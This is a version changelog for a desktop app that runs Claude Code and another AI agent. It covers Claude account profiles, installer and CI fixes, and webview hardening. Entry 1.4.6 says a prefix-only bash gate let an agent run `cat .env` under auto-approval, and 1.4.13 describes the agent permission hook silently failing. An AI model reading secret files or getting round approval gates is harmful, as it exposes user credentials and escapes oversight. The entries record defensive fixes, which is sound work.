- `docs/code/CONTAS-CLAUDE-proposta-20260905.md` + `.svg`: the proposal and its diagram,
  untouched but for a header that says what it is and points at the living document.
- `.continue/RETOMADA-CONTAS-CLAUDE-20260906.md`: the resumption note of 06/09, with a
  header stating what has closed since (PR #71 merged, worktree removed). What remains is
  the manual validation that needs a desktop session — which is exactly what `.continue/`
  is for.

Both indexes (`docs/README.md`, `.continue/README.md`) list them.


## 1.4.25 - Record the parallel carrier fix that master's 1.4.22 had already landed

The 1.4.21 commit bumped `version.md` and nothing else: `package.json`,
`package-lock.json`, `claude-runner/package.json`, `src-tauri/Cargo.toml`,
`src-tauri/Cargo.lock` and `src-tauri/tauri.conf.json` stayed at 1.4.20, and the CI's
`prova:bump` went red on 07/09 with *"6 carriers off"*. The `npm run version:sync` that
fixes it had been run and was sitting in the working tree for a day, uncommitted
(finding C1 of `REVISAO-20260908.md` in the route repository). The `pre-push` hook refuses
a repeated version against the remote, so 1.4.21 could not be completed in place — the
same subject the repository already used in 0.11.18 of `shvia-code` and 0.6.2 of
`shvia-site`.

**This was written offline as 1.4.22 and has been renumbered twice.** While it sat
unpushed, the 1.4.22 of `master` — *"the runner installer copies every file the runner
imports"* — ran the same `version:sync` inside its own bump and closed C1 there; its
`### Version carriers` section is that record. So the seven files were already in
agreement when this commit arrived: what it adds is the bump, not the reconciliation,
which is why its subject no longer claims the carriers catch up here. The first renumber
aimed at 1.4.23; by the time it was ready `master` had taken 1.4.23 **and** 1.4.24 (the
latter across four commits), so it landed at 1.4.25.

The entry is kept rather than dropped because the log is where the work is: two sessions
branched off 1.4.21 and fixed C1 in parallel, neither seeing the other, and the duplicate
1.4.22 that resulted is worth being able to find later.

**The hook cannot catch this class, by construction.** `pre-push` compares one line of
`version.md` against the remote default branch, so it sees a repeated version only when
the *tip* repeats one. A duplicate buried inside unpushed local history never reaches that
comparison, and the `commit-msg` hook — which does check the subject against
`version.md` — provably does not run during a rebase, as its own header says. What
actually refused the first push here was git, on non-fast-forward. Two sessions committing
against the same parent will keep minting the same number; the guard is a net under it,
not a lock.

## 1.4.24 - macOS keys Claude Code credentials by another variable, and the account picker never saw it

On the owner's Mac the account picker offers **one** entry, `Padrão do sistema`. Nothing is
broken: `semente()` seeds a named profile only when its directory exists, and the two names
it knows — `~/.claude-blue3` and `~/.claude-pessoal` — are not on this machine.
`contas-claude.json` is `{"contas": [], "selecionada": "padrao"}`, which is the honest
answer to what the seed was asked.

The seed was asked the wrong question. Measured 08/09/2026 (macOS 25.6, `claude` 2.1.265):
the owner's two accounts are behind shell **functions**, not aliases, and they export
**`CLAUDE_SECURESTORAGE_CONFIG_DIR`** — `~/.claude-cred-pessoal` and `~/.claude-cred-blue3`
— never `CLAUDE_CONFIG_DIR`. Both directories are empty, which is exactly right: on macOS
that variable is a **key string**, not a store, and the credential is in the Keychain.

### What the two variables do, read from the client

The Keychain service name is `Claude Code-credentials`, suffixed with
`-<sha256(dir)[0:8]>` where `dir` is `CLAUDE_SECURESTORAGE_CONFIG_DIR` if set, otherwise
`CLAUDE_CONFIG_DIR`, and unsuffixed when neither is set. **The two variables feed the same
key**; `CLAUDE_CONFIG_DIR` merely also moves the configuration home — settings, history,
`projects/`, `sessions/`. Checking presence only (never content, no `-w`, no prompt), this
Mac holds three logins: the unsuffixed default and the two suffixes derived from the
`-cred-` directories. The suffixes derived from `~/.claude-blue3` and `~/.claude-pessoal`
are absent.

### Why widening the hardcoded list would not have worked

Registering `~/.claude-cred-blue3` as a `dir` makes `aplicar()` export it as
`CLAUDE_CONFIG_DIR`, and the result differs by operating system. On Linux the directory has
no login and the turn dies with `Not logged in` (measured 05/09). On macOS the hash is the
same whichever variable carries the path, so the client finds the **right credential** and
pairs it with a **blank configuration home** it populates on the spot — no error, account
right, settings and history silently forked. One entry, two wrong answers. Which variable a
profile means has to be recorded, not inferred from a path.

### And the Linux discriminator does not reproduce here

`--modelos` distinguishes nothing on macOS/2.1.265: under a scrubbed environment the
catalogue is identical with and without the variable. Worse, the first comparison was run
from inside a Claude Code session and *did* show a difference — the session's own
`ANTHROPIC_BASE_URL` and `CLAUDE_CODE_*` host-auth variables, not the variable under test.
Both facts are written down so the next person does not re-propose the method or repeat the
contaminated measurement.

Documentation only — no behaviour changes in this version. The module docblock, which
stated the alias layout as fact, is corrected to describe the machine that was actually
measured. The proposal for what to build (which variable a profile names, how a profile
gets registered at all, how the screen should report a profile with no login) is WIP in
`.continue/contas-claude-macos.md` and is **not decided**.
## 1.4.23 - claude-runner is a separate optional install, in the comments and on the screen

`code_bridge.rs:157` claimed that "o `anna` e o `claude-runner` vêm EMBUTIDOS no app
instalado". Half of that was false, and it is the expensive half.

Measured on 08/09:

| | declared in `tauri.conf.json` | in `build-local.sh` | in `/Applications/ShvIA.app/Contents/MacOS/` |
|---|---|---|---|
| `anna` | `externalBin: ["binaries/anna"]` | staged by `[D5]` / `stage-anna.mjs` | present |
| `claude-runner` | absent | no step | **absent** |

The runner has never been packaged. It arrives through `claude-runner/install.sh`, which
leaves a wrapper in `~/.local/bin` — a **separate and optional** install, which is why
`resolve_bin`'s step (1), "next to the app's executable", can only ever hit for `anna`.

🔴 **What the wrong comment cost.** On a machine without the runner the app says
`claude-runner não encontrado`. Read next to a comment promising the binary ships inside
the bundle, that sentence describes a **packaging regression** — something that fell out
of the installer — and the diagnosis goes looking for it in the build. It is the second
time in two days that this message pointed a diagnosis at the wrong layer; the **1.4.22**
entry, directly below, is the first. Documentation that contradicts the code is the
failure mode `CLAUDE.md` names, and here it had already been paid for twice.

### The comments now state what is measurable

`code_bridge.rs:157` says which engine is embedded, which one is not, and how the second
one arrives. The `resolve_bin` docblock — correct but silent on the point — now says
outright that the bundled-beats-PATH rule is an `anna` rule, and that a missing runner is
an optional install that was never done, **never** a packaging regression.

### And the screen stops being a dead end

Two paths discover the runner's absence, and only one of them said what to do about it:

- `spawn` (`:720`) — named `install.sh` and `claude login`. Fine.
- the catalogue (`claude_models`, `:340`) — answered `claude-runner não encontrado`, dry.

The dry one is the one the user actually reads. The page requests the model list to draw
the selector, so it fires **before** any turn exists: whoever has not installed the runner
hits the catalogue first, and got the message that offered no way out, while the sentence
that would have helped sat on a path they had not reached yet.

Both now return `ERRO_RUNNER_AUSENTE`, one constant instead of two literals, so the next
edit to the wording cannot fix one path and leave the other behind. The other two
catalogue failures stay distinct — `resposta do claude-runner ilegível` and `falha ao
listar modelos` — because "not installed", "installed and unreadable" and "would not
start" are three different diagnoses and 1.4.22 is what happens when they blur.

Portuguese text, kept: this is user-facing product copy, the one carve-out to the
English-only rule.

Green on 08/09: `cargo test` 88 passing, `cargo clippy --locked --all-targets -D warnings`
silent, and `prova:politica` / `prova:runner-version` / `prova:bump` / `prova:doc` all OK.

## 1.4.22 - the runner installer copies every file the runner imports, and proves the install loads

`claude-runner/install.sh` copied three files — `claude-runner.mjs`, `package.json`,
`package-lock.json`. Since the **1.4.7** (03/09) the runner also imports `./politica.mjs`,
and that commit is the one that last touched the installer without adding the file to the
`cp`. Every install since then finished by printing `✓ claude-runner instalado` and then
died on the first call:

```
Error [ERR_MODULE_NOT_FOUND]: Cannot find module '…/shvia-claude-runner/politica.mjs'
```

🔴 **And the screen blamed the wrong thing.** `code_bridge.rs:340` answers a failed
`--modelos` with `claude-runner não encontrado`, which is the message for a **missing
binary**. The binary was there and executable; what was missing was a file next to it. On
08/09 that sent a diagnosis looking for a packaging regression in a Modo Code delivery that
had nothing to do with it.

### The fix, and the guard that keeps it fixed

The `cp` gains `politica.mjs`. One line — and one line is exactly what came back five days
ago, so it does not travel alone: before printing `✓`, the installer now **imports the
installed module**, which exercises the whole chain of local imports. A new local import
that nobody adds to the `cp` now fails in the installer, naming the missing file, instead
of failing on somebody's screen under a message about a binary.

Proof by reversion, run on 08/09: with the old `cp` line restored and the guard in place,
the installer exits **1** and prints the missing path. With both, `✓` and `--modelos`
answering the catalogue (Agent SDK 0.3.258).

### Version carriers

`npm run version:sync` ran with the bump, so the six carriers and `version.md` agree at
1.4.22 — `prova:bump` was **red on `master`** before this (carriers at 1.4.20, `version.md`
at 1.4.21), which is finding C1 of the 08/09 fleet review, and it goes green here.

## 1.4.21 - the git hooks arrive from repodocs and are enabled here

Both hooks of the standard now run here: `commit-msg`, which checks the shape of
the subject (`X.Y.Z - description`), refuses a Conventional Commits prefix and a
vague message, **and checks that the subject's `X.Y.Z` is the version this commit
carries in `version.md`**; and `pre-push`, which compares the local `version.md`
against the remote default branch for a repeated version and for one that moves
backwards.

The hook does **not** check the language and could not: what it measures is the
shape and the number.

Until now the commit rule lived here only as prose in `CLAUDE.md`, and prose is
what gets forgotten at the end of a long session. On 07/09/2026 the hooks were
enabled in 3 clones out of 58, and two repositories of the fleet were measurably
off the norm with nothing to say so.

Escape hatch, declared in both: `REPODOCS_NO_HOOK=1`. It exists so the hooks stay installed —
a guard with no declared bypass gets bypassed with `--no-verify`, which switches
off every guard at once. In a fresh clone, enable them with
`git config core.hooksPath tools/git-hooks`.

## 1.4.20 - Record the per-account turn that proves the config directory decides who authenticates

`--modelos` is a control channel: it proves the variable reaches the child, not that the
**authentication** changes. So the account feature shipped in 1.4.16 with its central claim
argued rather than measured.

Measured now, with the same argv and environment the spawn builds
(`--cwd <project> --aprovacao manual` plus `CLAUDE_CONFIG_DIR`), asking for one word:

| `CLAUDE_CONFIG_DIR` | answer | tokens |
|---|---|---|
| `~/.claude-blue3` | `ok` (model `claude-opus-5[1m] · anthropic (assinatura)`) | 6 |
| `~/.claude-pessoal` | `ok` (same) | 6 |
| a directory with no login | `Not logged in · Please run /login` | **0** |

**The third row is what closes the argument.** The first two on their own could be one
account answering twice — same subscription tier, same model, same everything. The negative
control is the only line that distinguishes "the variable is honoured" from "the variable is
read and ignored".

⚠️ It also measures exactly what `disponivel` does **not** promise: a directory that exists
with no login is `disponivel: true` and still runs no turn. The error arrives from the
official client, at turn time, because that is who knows. Nothing here tries to guess it
earlier.

Twelve tokens of subscription quota were spent to produce this table, on the owner's
explicit go-ahead. Documentation only; no behaviour changed.

## 1.4.19 - "Connect my CLI" writes into the selected account, not a fixed path

`cli_config.rs` writes the three `ANTHROPIC_*` variables into the Claude Code
`settings.json` so the CLI talks to the ShvIA gateway (ADR-026). The destination was
`~/.claude/settings.json`, hardcoded — which was correct until 1.4.16, when Code mode
started choosing between account profiles.

🔴 **From that release it was wrong, and wrong in the silent way.** Someone on
`Empresa · Blue3` clicking "Gravar no meu computador" configured the *other* account's
directory: the `env` block landed in `~/.claude` while Code mode kept reading
`~/.claude-blue3`. No error, nothing to see, and the discovery would come from someone
asking why the configuration "did not take".

This is Claude's own configuration, so it follows Claude's account profile. `padrao` still
means `~/.claude`.

- The directory comes from the **native** registry, never from the page — the page still
  sends only values and does not know profiles exist, so ADR-026 holds intact.
- The native confirmation dialog already shows the exact path before writing, so whoever is
  on the company account sees `~/.claude-blue3/settings.json` and decides.
- **Continue and `~/.shvia` do not follow it.** They are not Claude's; making its profile
  move someone else's file would be a side effect.
- A profile that does not resolve **fails loudly**. Writing to `~/.claude` as a consolation
  would configure an account the user did not choose — the same reasoning as the spawn.

Two cases in `cli_config` cover it: the destination still lands inside `$HOME` with a
profile, and two profiles never share a destination.

## 1.4.18 - Give CI the sidecar stand-in its Rust build has always needed

🔴 **`cargo test` in `ci.yml` had never once run.** Not "was failing recently" — never, in
any of the 13 runs since CI landed in 1.4.1. `src-tauri/binaries/` is gitignored on purpose
(the `anna` sidecar depends on the build machine, ADR-021, and is staged by
`stage-anna.mjs`), but `externalBin` in `tauri.conf.json` makes the Tauri build script
*require* the file. On a clean checkout the crate does not compile:

```
resource path `binaries/anna-x86_64-unknown-linux-gnu` doesn't exist
```

Reproduced here with a fresh `git clone` of this repository — same message, and the suite
runs 89/89 the moment an empty file with the right name exists.

⚠️ **This is the third guard found stacked behind another in one day**, and the shape is
the same every time: the carriers step failed first (since 1.4.9), so CI never reached
`cargo test`; fixing that in 1.4.13 exposed an unpinned action; fixing that in 1.4.15
exposed this. **A red run says one thing and hides the rest** — the first failing step is
the only one anyone reads, and nothing in the output distinguishes "the later steps are
fine" from "nobody has looked at them since they were written."

The claim in `CLAUDE.md` that "testes (Rust/lint) já rodam via `.github/workflows/ci.yml`
desde 01–02/09/2026" was therefore never true of the Rust half. `npm run prova:politica`
and the version-carrier proof did run; `cargo test`, `clippy` and `cargo deny` did not.

The stand-in cannot leak into anything: nothing in CI executes the sidecar, and CI does not
package — the release build is local by decision (`docs/build.md`).

## 1.4.17 - Name the engine that actually failed to start

`spawn` answered `falha ao iniciar anna` whichever engine it had just tried, so a failure
in the Claude Code engine sent whoever was diagnosing it to look at the other binary.

It matters more now than it did yesterday: this is the message that shows up when an
account profile fails to launch (ADR-033), and account profiles are the newest reason for
a spawn to fail. The string uses `exe_base`, which is already the variable that chose the
binary two lines above.

## 1.4.16 - Model discovery and spawn run under the selected Claude account

Code mode could only ever reach whichever account the CLI's default directory held. The
owner's two subscriptions live behind two shell aliases (`claude-b3` → `~/.claude-blue3`,
`claude-me` → `~/.claude-pessoal`), and the Desktop never goes through a shell — it spawns
`claude-runner` directly, with no `CLAUDE_CONFIG_DIR` at all.

- `src-tauri/src/contas_claude.rs` is the registry: `contas-claude.json` in the app config
  directory, next to `pastas-autorizadas.json`. The two known profiles are seeded **only
  when their directory already exists**; nothing is created, and no shell alias is parsed.
  A second machine registers its own path by hand, and every entry is revalidated on each
  read (id shape, absolute path inside `$HOME`).
- The bridge gains `claudeAccounts` and `claudeAccountSelect`; `claudeModels` takes an
  `accountId`; `spawn` takes one and echoes the resolved id and label back. **No path
  crosses the bridge** — not in, not out, not in an error.
- `claude_models` now *requires* the resolved directory as an argument. While it asked for
  nothing, it and `spawn` were two independent routes to the same binary and nothing made
  them agree on the account — and the catalogue is per subscription, so disagreeing means
  offering a model on screen that the turn will refuse.
- `CLAUDE_CONFIG_DIR` is set with `Command::env`, never `std::env::set_var`: two windows
  can hold two accounts at once.
- An unknown id, or a profile whose directory is gone, **fails loudly**. There is no
  fallback arm to the default account.

🔬 **Why the missing-directory case is a refusal and not a pass-through.** Measured with
`--modelos` under three directories: both real profiles answer with the subscription
catalogue, and an **empty** directory answers with `$5/$25 per Mtok` — the SDK created
`.claude.json`, `projects/`, `sessions/` and `backups/` inside it and carried on without a
subscription rather than complaining. A profile whose folder had moved would have run the
turn outside the subscription, silently, with the right account name on screen.

The web half (the CONTA selector) ships separately and is gated on `recursos.conta`, so an
older shell keeps today's control row instead of a selector it would ignore.

## 1.4.15 - Pin the release workflow's checkout by SHA, like every other action

`toda_action_do_ci_esta_pinada_por_sha` has been red since it was written in 1.4.7:
`release.yml` has carried `actions/checkout@v5` since 1.3.4, and a moving tag is a third
party who can change what runs with `contents: write` in this repository.

⚠️ **The guard never got to say so.** `cargo test` runs after "Portadores de versão
alinhados" in `ci.yml`, and that step had been failing since 1.4.9 — so CI stopped before
reaching the test, eight runs in a row. Fixing the carriers in 1.4.13 is what made this
visible. A guard behind a failing guard reports nothing, and the run is red either way, so
nothing in the output says a second one is also broken.

Pinned to `fbc6f3992d24b796d5a048ff273f7fcc4a7b6c09` (`v5.1.0`, resolved through the GitHub
API), with the version in the comment the guard also requires.

## 1.4.14 - Normalize subscription auth before every SDK entry point

The block that strips `ANTHROPIC_API_KEY` from the runner process sat *below* the
`--modelos` branch, and that branch calls `process.exit()`. So model discovery went
through `query()` with the key still in the environment while turns went through it
without — two authentications in one runner, decided by which flag was passed.

🔬 **Measured here, with a deliberately fake key in the environment.** Same command,
before and after, differing only in this ordering:

```
before: "description":"Use the default model (currently Opus 5 (1M context)) · $5/$25 per Mtok"
after:  "description":"Opus 5 with 1M context · Best for everyday, complex tasks"
```

The catalog the MODEL selector shows was the **pay-per-token** one while the session that
actually ran was the subscription. Nothing failed; the list was plausible either way, which
is exactly why nobody would have gone looking.

The block moves above the SDK's dynamic import, so it covers `--modelos` and `runTurn`
alike. `--version` stays above it: it answers without the SDK at all, and stripping an
environment variable to print a version number is work with no reader.

## 1.4.13 - Restore the edit-tool set the permission hook lost

`claude-runner.mjs` passed `edicao: EDIT_TOOLS` to the permission decision, and
`EDIT_TOOLS` was neither declared nor imported anywhere. The definition
(`new Set(["Write","Edit","MultiEdit","NotebookEdit"])`) left in 1.4.7, when the policy
was extracted into `politica.mjs`; the reference stayed behind.

🔴 **The consequence was not cosmetic.** `preToolUse` builds that object literal *before*
calling `decidir()`, and an undeclared name in ESM is a `ReferenceError` — so the hook
threw on **every tool call, at every approval level**. The `PreToolUse` hook is the whole
permission policy of Code mode (ADR-032): it is what emits `gate_request` and makes the
approval card appear. It was off the air for two days and nothing said so.

**Why no proof caught it.** `politica.test.mjs` declared its own local copies of the read
and edit sets and exercised `decidir()` with those, so it never touched the file where the
name was missing. `node --check` only parses. `prova:runner` cuts two functions out of the
source with a regex and never reaches the hook.

- Both sets move to `politica.mjs` as `LEITURA` and `EDICAO` and are exported; the runner
  and the test import the same ones. Two copies of one fact were what hid the defect.
- `politica.test.mjs` asserts the content of both sets, including that `WebFetch` and
  `WebSearch` stay out of the read set (ADR-032).
- Content is not loading, so the trigger is separate: `npm run prova:runner-version` runs
  `claude-runner --version`, which links `politica.mjs` statically and answers before the
  SDK's dynamic import. A missing named import fails there. It is a CI step now.
  Proved by reversion: dropping the `export` keyword turns both the script and the test
  red, and restoring it turns them green.

The version carriers had drifted to 1.4.8 since 1.4.9 (four doc-only commits bumped
`version.md` without `npm run version:sync`), which is why CI was failing at "Portadores de
versão alinhados" on master. The bump in this commit realigns all six.

## 1.4.12 - Move the unimplemented account-profile proposal out of docs

Move the proposal and its SVG mockup to the owner's shared `.continue/code/`
workspace directory. Keep `docs/` for implemented functionality. The destination
is outside this repository, so the working proposal is no longer versioned here.

## 1.4.11 - Plan selectable Claude Code account profiles

Add an implementation proposal and a composer-layout mockup for company and
personal Claude Code profiles. The plan maps the existing local aliases to
child-process configuration, covers account-scoped discovery and session
isolation, and defines cross-repository delivery and acceptance tests.
Documentation only; account switching is not implemented in this release.

## 1.4.8 - COMMIT-RULE replaces the COMMITTER delegation: the agent commits again

The `PS — Commits: a skill COMMITTER cuida disso` block in this repository's
agent instructions said that committing and pushing were not the agent's job,
because a cron cycle would package the commit from the changelog entry. That
skill was switched off across the fleet on 03/09/2026 — `.committer.yml` here is
`enabled: false` and nothing reads it any more. Switching off the automation did
not unwrite the delegation, so the instruction stayed behind pointing at a cycle
that no longer runs: an agent reading it stops at a dirty working tree that
nothing is watching.

Replaced by the `COMMIT-RULE` echo block, whose single source is
[samirhvbr/repodocs `docs/versioning.md`](https://github.com/samirhvbr/repodocs/blob/master/docs/versioning.md#who-commits-and-when)
(ADR-016 there). It says the opposite and says it in one place for the whole
fleet: the agent commits, nothing is reported as finished until it is committed,
one subject per commit, and a large delivery is split into blocks grouped by
subject. Being a delimited block rather than per-repo prose is the point — the
COMMITTER rollout put bespoke wording into 42 files and left no mechanical way
to find and replace it when the decision behind it was reversed.


## 1.4.7 - the two Modo Code documents enter the index, and an orphan doc starts failing the build

Finding **D-DOC-10** of the September 2026 review.

- 🟢 **`docs/code/F0-mapa.md` and `docs/code/MODO-CODE-20260709.md` are in `docs/README.md`.**
  Neither was linked from anywhere — the whole `docs/code/` subdirectory was invisible to
  anyone navigating the index. `F0-mapa.md` still carries *"aguardando ratificação do Samir"*
  in its header; it was ratified by the facts (the bridge has existed since 1.1.x and has
  since been through findings F-12, F-13 and F-15), so the index entry says it is a record of
  what was known before the code was written, rather than a decision still pending.

- 🟢 **New ruler `todo_doc_e_alcancavel`:** every `.md` under `docs/` must be the target of a
  markdown link from some index or from another document. It does not judge whether a
  document is current — only whether you can *reach* it. A new `.md` turns `cargo test` red
  until someone decides where it belongs in the index, which is exactly the decision nobody
  makes when a file simply appears.

**Measured.** 78/78 green, clippy clean. Reversion: removing the two index rows → red,
naming `docs/code/F0-mapa.md`.

## 1.4.6 - CI actions get pinned by SHA, the `anna` floor rises with a reason, and the AGENTS×CLAUDE mirror gets a guard

Findings **F-09**, **F-21** and **F-30** of the September 2026 review.

- 🟢 **Every `uses:` in `ci.yml` is pinned to a commit SHA**, with a comment naming the
  version (F-09). A tag is a moving pointer and an action runs with this workflow's
  permissions. New ruler `toda_action_do_ci_esta_pinada_por_sha` sweeps the whole workflow
  directory, so a future workflow is measured just by existing.

- 🟡 **`ANNA_MINIMO` rises from 0.11.4 to 0.11.9** (F-30) — and the file's own rule was
  honoured: *"ao subir este piso, escreva o PORQUÊ"*. Two defects that hurt **here**, in the
  shell, specifically:

  1. Without the `bash` time cap that kills the process **group** (SHVIA-CODE's F-04), a tool
     that hangs holds the sidecar forever. In the desktop the `anna` is a child of the app:
     the user has no Ctrl-C to give, only killing the whole app. In a terminal that is an
     annoyance; embedded, it is a hang with no exit.
  2. Up to 0.11.8 the `bash` gate matched only the command **prefix**, so `cat .env` ran in
     **auto** (F-02) — and it is the shell that points `anna` at the user's real project
     folder, with the Modo Code page coming from the server and updating itself.

  The floor is 0.11.9 and **not** 0.11.11, though the CLI is at 0.11.12: 0.11.10 (HTML
  escaping in `anna stats`) and 0.11.11 (`cargo deny`) change nothing the bridge depends on.
  A floor is the lowest version that is safe to package, not the newest number.

- 🟢 **`AGENTS.md` and `CLAUDE.md` are byte-identical below the H1** (F-21), which both files
  already demanded of themselves — and both violated. Not carelessness: the block that
  differed was precisely the one saying *"this file is the mirror of the other"*, and written
  in the first person it **cannot** be identical in both. The rule was impossible to satisfy,
  which is how an instruction without a guard rots — nobody notices it is asking for the
  impossible. The pointer is now written in the third person, naming both files, and
  `agents_e_claude_sao_espelho` checks it on every `cargo test`.

**Measured.** 77/77 green, clippy `-D warnings` clean. Reversions: a loose action in a new
workflow → red; one extra line in `AGENTS.md` → red.

## 1.4.5 - the microphone only for the server and only the microphone; Linux voice starts requiring the session token

Finding **F-16** of the September 2026 review. Companion to SHVIA-WEB (the entry titled
"A voz do desktop passa a exigir o token da sessão"); the two must land together, or this
one after it.

- 🟠 **`shviaTts` now checks the capability token.** The native message handler exists for
  **every frame** of the webview, so a cross-origin `<iframe>` embedded in a ShvIA page
  reached it directly: it could speak arbitrary text through the host's `spd-say` and
  cancel speech with `spd-say -C`, which acts on the whole speech-dispatcher daemon and so
  left the app's boundary. `pedido_de_voz()` now drops any payload without the session
  token — silently, because a reply would turn the handler into an oracle for guessing it.
  `TTS_BRIDGE_JS` gives the page the only remaining door, `window.__shviaTts`, injected
  (like `BRIDGE_JS`) solely into pages served by a `SERVER_HOSTS` host.

  This is the gate `code_bridge::handle_message` has applied to `shviaCode` since F-12. It
  never covered voice — not because anyone judged voice harmless, but because the second
  bridge was registered later on the same `user_content_manager` and **a second bridge does
  not inherit the first one's gate**.

- 🟠 **Media permission stops being granted to whatever is loaded.** `permite_midia()`
  replaces the unconditional `req.allow()` on every `UserMediaPermissionRequest` with two
  narrowings: the main frame must be a ShvIA server host over https (the local shell has no
  capture UI and never needs a device), and only **audio** is granted — SHVIA-WEB's three
  `getUserMedia` call sites all ask for `{audio}`, so the camera was a standing grant with
  no product behind it. Anything else is now `req.deny()`.

  **Measured limitation, 02/09/2026.** WebKitGTK carries no origin and no frame on the
  request: `webkit2gtk 2.0.2` exposes exactly two getters on `UserMediaPermissionRequest`,
  `is-for-audio-device` and `is-for-video-device`. So an iframe inside a ShvIA page still
  asks with the main frame's URI and still gets the microphone; nothing in this API can
  tell the two apart. To re-check after a crate bump, look for an origin or frame getter in
  `~/.cargo/registry/src/*/webkit2gtk-*/src/auto/user_media_permission_request.rs`. While
  there is none, this is as narrow as the API allows — and it is written down rather than
  left to be noticed again.

**New ruler — `todo_handler_nativo_tem_porta_de_token`.** It does not assert "`shviaTts`
checks the token"; it counts **registered native handlers against token gates**. Registering
a third `messageHandler` without a gate turns `cargo test` red before it becomes surface —
the same shape of defect as `containerDo` (E-5) and the two window builders (F-15): the copy
is not born wrong, it is born without the rule.

Its first run failed by counting `fn pedido_de_voz(` as a gate — a ruler matching its own
definition. It counts calls now.

**Measured.** 75/75 green. Three reversions, three reds: dropping the token check (1 red),
granting video again (2 red), registering a third handler without a gate (1 red).
`cargo clippy --all-targets -- -D warnings` clean.

**Not proven here.** The WebKitGTK runtime behaviour — that the shim reaches the page, that
`req.deny()` on video is invisible to the user, that voice still works on the Linux desktop
— has no automated coverage: it needs the packaged app on a Linux desktop. Smoke test: open
a chat, press "listen" on an answer (must speak in pt-BR and the button must return from
"Parar" to "Ouvir"), then press the microphone in the composer (must still record).

## 1.4.4 - the runner gets its lock back, the dev audit goes to zero, and the state doc gets a ruler instead of a fourth cleanup

Findings **F-18**, **F-19** and **F-22** of the September 2026 review.

### F-18 · deleting the lock did not deliver freshness, it moved the staleness

Since 21/08 `claude-runner/install.sh` did `rm -f package-lock.json` before installing, for a
good reason: the Modo Code catalogue comes from the Agent SDK, so **the SDK version is the
catalogue**, and a stale lock kept the selector offering "Opus" = Opus 4.8 weeks after Opus 5
shipped.

🔴 **Measured on 02/09, it was not working.** This machine ran SDK **0.3.239** while a fresh
resolve of the very same `^0.3.239` gives **0.3.258** — nineteen releases apart. Without a
lock, the installed version is whatever was latest *the last time somebody happened to
reinstall*. That is the same staleness the deletion was meant to prevent, now unreviewable as
well, in a component that executes tools on the developer's machine.

The tradeoff was real; the sides were mislabelled. What ages is not "having a lock" — it is a
lock **nobody updates**, and a floating range is a lock nobody can see.

So: the lock is versioned, `install.sh` uses `npm ci`, and refreshing is one command —
`npm run runner:sdk-bump`, which updates the SDK and **prints the resulting catalogue**.

That last part is the point, not decoration. Exercised across two versions it shows the model
list actually changing: `claude-fable-5[1m]` at 0.3.250 became `claude-fable-5-1[1m]` at
0.3.258. The risk that motivated the 21/08 decision is now *observable* instead of invisible.

### F-19 · dev advisories

`nanoid` and `postcss`, both high, both build-only (`npm ls --omit=dev` finds neither).
`npm audit fix` — **zero vulnerabilities**, and `npm run build` still produces the bundle.

### F-22 · the third manual sanitation, replaced by a check

`.continue/estado-atual.md` described **1.1.34** with the repository at 1.4.3, and
`docs/funcionalidades.md` stopped at **0.18.1** — an entire major line missing.

The detail that decides the fix is inside the file: it already carried a note saying *"Saneado
em 07/08/2026 — este arquivo estava descrevendo a 0.8.0"*. The sanitation had been done before,
by hand, for exactly this reason, and the drift came straight back. A third one would buy a few
weeks.

`scripts/prova-frescor-da-doc.mjs` compares what each document claims against `version.md` and
fails when the gap passes tolerance. It is in CI. Both documents were brought current in the
same commit — a guard added while the thing it guards is broken is a guard that starts life
disabled.

🐛 **Two mistakes of mine, both caught by running it.** The checker first read both files the
same way and reported `funcionalidades.md` as "1002 minors behind" — its first `0.2.0` is the
oldest *entry* in a per-version log, not a claim about the document; the right signal there is
the highest version mentioned. And the distance arithmetic printed "986" across a major
boundary. Numbers nobody believes produce checks nobody reads.

## 1.4.3 - Rust advisories start being measured, and the first run found the pin the report itself predicted

Findings **DEP-3** and **F-31** of the September 2026 review.

None of the three Rust repositories measured RustSec advisories, while the third-party
sibling `ai-memory` in the same folder already had a `deny.toml`.

### 🔴 F-31 predicted the exact hole, and it was there

The finding said the `time = "=0.3.41"` pin — documented debt because of `wry`'s `cookie` —
"is the typical case where an advisory would go unnoticed". It had one:
**RUSTSEC-2026-0009**, a stack-exhaustion DoS.

And the pin turned out to be **movable with no code change at all**: `time = "=0.3.47"`
compiles, the lock resolves, and the suite stays at **72/72**. The comment said "remove when
wry/cookie move to a version that accepts the new `time`" — measurement says that already
happened and nobody re-checked. The same bump was applied to SHVIA-MOBILE.

### What `deny.toml` carries, and why each line is there

`cargo deny check advisories` was clean on nothing: **19 advisories** in this tree.

- **16 `unmaintained`**, all from Tauri's own dependency graph — the GTK3 bindings via
  `tray-icon`/`libappindicator`, `proc-macro-error`, and the `unic-*` tables. Every one of
  them says "No safe upgrade is available!". They leave when Tauri moves to gtk4, which is
  not a decision this repository can take.
- 🔴 **2 real vulnerabilities in `quick-xml` 0.38.4** that cannot be closed here. It **does
  ship in the binary** — `tauri → plist → quick-xml`, a normal dependency, checked with
  `cargo tree -i quick-xml -e normal`, not assumed. The fix is `>= 0.41` and `plist 1.8.0`
  requires `^0.38`, so `cargo update -p quick-xml` locks zero packages. What bounds it:
  `plist` parses the app's own bundle metadata, and no code here feeds it XML from a user, a
  document or the network.
- **1 in `time`**, fixed rather than ignored.

Every `ignore` entry has a written `reason` — the same doctrine as
`scripts/prova-auditoria.mjs` in SHVIA-WORKSPACE. An exception is debt with a reason and a way
to re-check it; "we'll look later" is not a reason, and a stale reason is worse than none
because it reads as a decision.

Wired into `.github/workflows/ci.yml`. Measured on both sides: dropping one `ignore` entry
turns the check red, and putting the `time` pin back to 0.3.41 brings RUSTSEC-2026-0009 back.

## 1.4.2 - a `target=_blank` window stops being a second window with rules of its own

Finding **F-15** of the 01/09/2026 technical review.

Windows opened by `target=_blank` were born from a `WebviewWindowBuilder` of their own, with
`title` and `window_features` and **nothing else**: no `on_navigation`, no `on_page_load`, no
icon, no `min_inner_size`, no close handler.

🔴 **The consequence that matters is the first one.** Without `on_navigation`, an external link
clicked inside that window **navigates inside the app** instead of going to the OS browser. A
third-party site takes over a window titled "ShvIA", wearing the application's frame — which is
the classic phishing shape. There was no native exposure (the bridges were not installed
either), so the perimeter broken was UX, not the filesystem.

**The fix is the same as everywhere in this review: one definition.** `build_shvia_window` now
takes the URL, and `on_new_window` calls it instead of building on the side. Two windows with
different rules is the defect shape of `containerDo` (E-5) and of the two update paths (G-21) —
the second copy is not born wrong, it **ages on its own**.

⚠️ **`window_features` was deliberately left out.** It comes from the PAGE
(`window.open(..., "width=300")`), and a 300px window with no bar is the other classic phishing
shape; the size of the app's window is the app's decision. Checked before deciding: the web app
